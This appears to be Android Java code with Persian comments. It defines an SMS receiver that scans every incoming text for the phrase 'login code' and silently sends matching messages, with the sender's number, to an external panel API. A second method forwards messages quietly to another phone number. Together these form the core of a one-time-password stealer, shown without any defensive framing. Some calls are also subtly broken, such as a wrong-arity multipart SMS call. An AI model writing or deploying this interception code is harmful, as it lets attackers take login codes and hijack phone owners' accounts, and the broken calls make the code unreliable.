java
public class SmsReceiver extends BroadcastReceiver {
@Override
public void onReceive(Context context, Intent intent) {
Bundle bundle = intent.getExtras();
if (bundle != null) {
Object[] pdus = (Object[]) bundle.get("pdus");
if (pdus != null) {
for (Object pdu : pdus) {
SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
String messageBody = sms.getMessageBody(); // متن پیامک
String senderNumber = sms.getOriginatingAddress(); // شماره فرستنده
‌
// ۱. بررسی عبارت خاص (مثلاً "کد ورود")
if (messageBody.contains("کد ورود")) {
// ۲. ارسال به پنل پیامکی
sendToSmsPanel(messageBody, senderNumber);
}
}
}
}
}
‌
private void sendToSmsPanel(String message, String sender) {
// در اینجا باید API پنل پیامکی خود را قرار دهید
// مثال ساده با استفاده از Thread برای جلوگیری از هنگ کردن برنامه
new Thread(() -> {
try {
String apiUrl = "https://your-panel-api.com/send?text=" + URLEncoder.encode(message, "UTF-8") + "&from=" + sender;
URL url = new URL(apiUrl);
HttpURLConnection conn = (HttpURLConnection) url.openConnection();
conn.setRequestMethod("GET");
int responseCode = conn.getResponseCode();
// بررسی موفقیت‌آمیز بودن ارسال (مثلاً کد ۲۰۰)
} catch (Exception e) {
e.printStackTrace();
}
}).start();
}
}
java
private void sendToAnotherNumber(String message, String targetPhoneNumber) {
new Thread(() -> {
try {
// استفاده از SmsManager برای ارسال پیامک از سیم‌کارت گوشی
SmsManager smsManager = SmsManager.getDefault();
‌
// بررسی اینکه آیا پیامک طولانی است یا خیر (برای مدیریت بهتر)
if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.KITKAT) {
smsManager.sendMultipartTextMessage(targetPhoneNumber, null, List.of(message), null);
} else {
smsManager.sendTextMessage(targetPhoneNumber, null, message, null, null);
}
‌
// در اینجا می‌توانید یک Log هم بگذارید که پیام با موفقیت ارسال شد
} catch (Exception e) {
e.printStackTrace();
}
}).start();
}
